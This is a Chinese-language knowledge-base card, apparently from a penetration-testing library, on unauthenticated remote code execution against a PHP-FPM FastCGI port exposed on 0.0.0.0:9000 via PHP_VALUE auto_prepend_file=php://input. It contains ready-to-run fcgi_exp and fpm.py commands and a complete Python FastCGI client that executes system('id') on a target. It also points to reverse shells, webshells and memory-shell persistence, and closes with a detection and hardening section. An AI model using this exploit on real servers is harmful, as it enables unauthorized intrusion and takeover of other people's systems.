---
id: web-php-rce-php-fpm-exposed-tcp-unauth-fastcgi-auto-prepend
title: PHP-FPM 监听 0.0.0.0:9000 未授权访问：直连伪造 FastCGI 请求，PHP_VALUE auto_prepend_file=php://input 执行任意代码
type: scenario
domain: web
path: web/php/rce
technique: php-fpm-exposed-tcp-unauth-fastcgi-auto-prepend
tags:
- php
- php-fpm
- fastcgi
- unauthorized
- rce
- auto-prepend-file
- allow-url-include
- exposed-service
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V916
  verified_at: '2026-11-17T17:38:18+08:00'
  notes: 已对照原文及 34 张图片核对：FastCGI Record 结构/type 表、PHP_VALUE+auto_prepend_file=php://input、fcgi_exp/fpm.py 命令、0.0.0.0:9000 暴露场景均与原文一致；与 gopher SSRF 卡为不同入口（直连 vs SSRF 投递），dedup_review 理由成立，独立成卡；卡内原生 Python 最小客户端为改编示例，未在本机实测
url: /docs/web/php/rce/web-php-rce-php-fpm-exposed-tcp-unauth-fastcgi-auto-prepend/
draft: false
kb_aliases:
- PHP-FPM 未授权访问
- php-fpm 9000 暴露
- FastCGI 未授权 RCE
- fcgi_exp 打 fpm
- fpm.py 利用
- 直连 fpm 执行命令
---

## 一句话结论

PHP-FPM 的 FastCGI 协议本身没有任何认证：当 `listen` 被配置成 `0.0.0.0:9000`（或端口被映射/暴露到可访问网络）时，任何能连上该 TCP 端口的人都可以冒充 Nginx/Apache 直接发送 FastCGI 记录，用 `SCRIPT_FILENAME` 指定服务器上任意已存在的 `.php` 文件，再用 `PHP_VALUE`/`PHP_ADMIN_VALUE` 设置 `auto_prepend_file = php://input` 和 `allow_url_include = On`，使 FPM 先执行 STDIN 中的 PHP 代码，形成未授权任意代码执行。

## 原理

- **FastCGI 协议没有认证机制**：它假设通信双方是同一台机器上的 Web 服务器与语言后端。FPM 的 master 进程收到 TCP 连接后，只按协议解析 Record（8 字节头：version、type、requestId、contentLength、paddingLength、reserved；type 1=BEGIN_REQUEST、4=PARAMS、5=STDIN、6=STDOUT），完全不校验对端身份。因此「谁能连上端口」就等于「谁能发任意 PHP 请求」。
- **SCRIPT_FILENAME 决定执行哪个文件**：FPM 从 PARAMS 的 name-value 对里取 `SCRIPT_FILENAME` 执行。自 PHP 5.3.9 起 FPM 增加 `security.limit_extensions`，默认只允许 `.php/.php3/.php4/.php5/.php7` 后缀，所以攻击者不能直接指向任意后缀文件，但指向服务器上任意一个已存在的 PHP 文件（默认页、框架入口、phpinfo 等）即可。
- **PHP_VALUE / PHP_ADMIN_VALUE 是 per-request 的 ini 覆盖通道**：`PHP_VALUE` 可设置 `PHP_INI_USER`/`PHP_INI_ALL` 级指令（`auto_prepend_file` 为 `PHP_INI_PERDIR`，`PHP_VALUE` 即可），`PHP_ADMIN_VALUE` 可设置包括 `PHP_INI_SYSTEM` 在内的所有指令（如 `allow_url_include`）。
- **auto_prepend_file + php://input**：把 `auto_prepend_file` 设为 `php://input`，PHP 在执行目标脚本前会先包含 STDIN（即 FCGI_STDIN 记录的内容）并当作 PHP 代码执行；`php://input` 是 URL 包装器，需要同请求内用 `PHP_ADMIN_VALUE` 打开 `allow_url_include = On`。于是「挑选已存在的 php 文件 + 关闭扩展限制不存在」的组合下，STDIN 里的 `<?php system('id'); ?>` 直接被执行。
- **与 CGI 的区别**：FPM 是常驻进程，无每请求 fork 的额外鉴权点；它面向的是「可信 Web 服务器」，把 DSN 暴露到公网/大内网即等于把解释器给了所有人。
- **注意 disable_functions**：原文 payload 里虽然带了 `disable_functions = `，但在运行期把它改空并不能恢复已被 `zend_disable_functions()` 从函数表删除的函数；若目标禁用了命令函数，应改走加载恶意 .so 的扩展路线（见关联卡）。本条链成立的前提是 `system` 等函数未被禁用。

## 触发条件

- PHP-FPM 的 `listen` 配置为 `0.0.0.0:9000`、容器端口映射、云安全组/防火墙放行 9000，或攻击者已处于可达该端口的内网。
- 目标上存在至少一个 PHP 文件（默认首页、框架入口、phpinfo 页面等），且后缀在 `security.limit_extensions` 允许列表内。
- `allow_url_include` 可以通过 `PHP_ADMIN_VALUE` 打开（常见默认配置允许；若 pool 中把相关 `php_admin_value` 固化或使用了限制覆盖的加固配置则可能失败）。
- 命令执行函数未被 `disable_functions` 禁用；若被禁用需结合 extension/.so 路线。

## 利用步骤

1. 探测 9000 端口：`nmap -p 9000 <ip>`；FastCGI 不是 HTTP，`curl` 不会得到正常响应，需按协议直接发包或用工具。
2. 确定一个服务器上已存在的 PHP 文件路径，如 `/var/www/html/index.php`（默认站点）或从报错/目录信息中获知。
3. 使用现成工具作为 FastCGI 客户端之一：
   - `fcgi_exp`（Go）：`./fcgi_exp system <ip> 9000 /var/www/html/index.php "id"`；
   - `fpm.py`（Python 2/3 兼容）：`python fpm.py <ip> /var/www/html/index.php -c "<?php system('id'); exit(); ?>"`。
4. 观察到 `uid=33(www-data)` 等输出即确认 RCE；随后可反弹 shell、写 webshell 或用 `auto_prepend_file=data:;base64,...` 做内存马持久化。

## PoC

工具命令（最小化）：

```bash
./fcgi_exp system 192.168.0.175 9000 /var/www/html/index.php "id"
python fpm.py 192.168.0.175 /var/www/html/index.php -c "<?php system('id'); exit(); ?>"
```

不依赖工具的 Python 最小客户端（本卡改写，未在本机执行）：

```python
import socket, struct

def ln(s):
    b = s.encode()
    return bytes([len(b)]) if len(b) < 128 else struct.pack('>I', len(b) | 0x80000000)

def nv(k, v):
    return ln(k) + ln(v) + k.encode() + v.encode()

def rec(t, content=b'', rid=1):
    return struct.pack('>BBHHBB', 1, t, rid, len(content), 0, 0) + content

code = b"<?php system('id'); ?>"
params = {
    'GATEWAY_INTERFACE': 'FastCGI/1.0',
    'REQUEST_METHOD': 'POST',
    'SCRIPT_FILENAME': '/var/www/html/index.php',   # 目标上已存在的 .php
    'SCRIPT_NAME': '/index.php',
    'REQUEST_URI': '/index.php',
    'PHP_VALUE': 'auto_prepend_file = php://input',
    'PHP_ADMIN_VALUE': 'allow_url_include = On',
    'CONTENT_LENGTH': str(len(code)),
}
body = b''.join(nv(k, v) for k, v in params.items())
data = (rec(1, struct.pack('>HBxxxxx', 1, 0))   # BEGIN_REQUEST, role=RESPONDER
        + rec(4, body) + rec(4)                 # PARAMS + 空 PARAMS 结束
        + rec(5, code) + rec(5))                # STDIN + 空 STDIN 结束
s = socket.create_connection(('target', 9000), timeout=5)
s.sendall(data)
while True:
    chunk = s.recv(4096)
    if not chunk:
        break
    print(chunk.decode('utf-8', 'replace'), end='')
```

## 变体与关联

- **SSRF 投递版**：攻击者无法直连 9000 时，用 SSRF 的 `gopher://` 发送同样伪造的 FastCGI 记录，见 [[web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend]]；只校验 `^https://` 的 SSRF 用 302 跳 gopher 的方式见 [[web-generic-ssrf-https-prefix-check-302-gopher-fastcgi]]。
- **FTP 包装器投递版**：只有 PHP 代码执行、可用 `file_get_contents`/`file_put_contents` 时，恶意 FTP 服务器 PASV 重定向把 FastCGI 报文打进本机 FPM，见 [[web-php-rce-ftp-wrapper-pasv-fastcgi-extension-bypass]]。
- **disable_functions 绕过版**：`PHP_ADMIN_VALUE: extension = /tmp/evil.so` 让 FPM dlopen 恶意共享库、构造函数在 C 层执行命令，见 [[web-php-rce-fastcgi-php-admin-value-extension-so]]。
- **持久化版**：`auto_prepend_file = data:;base64,...` 固化在 worker 内存形成 PHP 内存马，见 [[pentest-persistence-php-fpm-admin-value-autoprepend-memory-shell]]。
- **本地提权版**：全局可写 FPM Unix socket 被本地用户劫持，见 [[pentest-privilege-escalation-php-fpm-world-writable-socket]]。
- **边界**：FPM 只监听 Unix socket / 127.0.0.1 且无 SSRF、`security.limit_extensions` 严格且找不到可执行 PHP 文件、`allow_url_include` 无法覆盖、命令函数被禁且无法加载 .so 时，本条链不适用。

## 检测与防御

- **暴露面**：FPM 只监听 Unix socket（`listen = /run/php/php-fpm.sock`）或 `127.0.0.1:9000`，并设置 socket 权限；云安全组/主机防火墙默认拒绝 9000 入站，禁止容器把 9000 映射到宿主机公网。
- **配置**：`security.limit_extensions = .php`；`allow_url_include = Off`；pool 中固定 `php_admin_value[auto_prepend_file]` 为空并尽量避免不必要的 ini 覆盖；`clear_env = yes`；`disable_functions` 禁用 `system/exec/shell_exec/passthru/proc_open/popen` 等。
- **检测**：FPM 开启 `access.log` 后关注异常的 `SCRIPT_FILENAME` 与带 `PHP_VALUE`/`PHP_ADMIN_VALUE`、`auto_prepend_file`、`php://input` 的请求；网络侧对 9000 端口出现非 Nginx/Apache 来源的连接告警；主机侧监控 FPM 进程接收的异常 FastCGI 流量与随后产生的子进程（`system` 调用）。
- **响应**：发现暴露后立即改为 Unix socket/回环监听并阻断端口；排查是否已有 `auto_prepend_file` 内存马，逐个 worker 回收或重启 FPM；检查 Web 目录与 `/tmp` 是否出现新 `.so` 或 webshell。
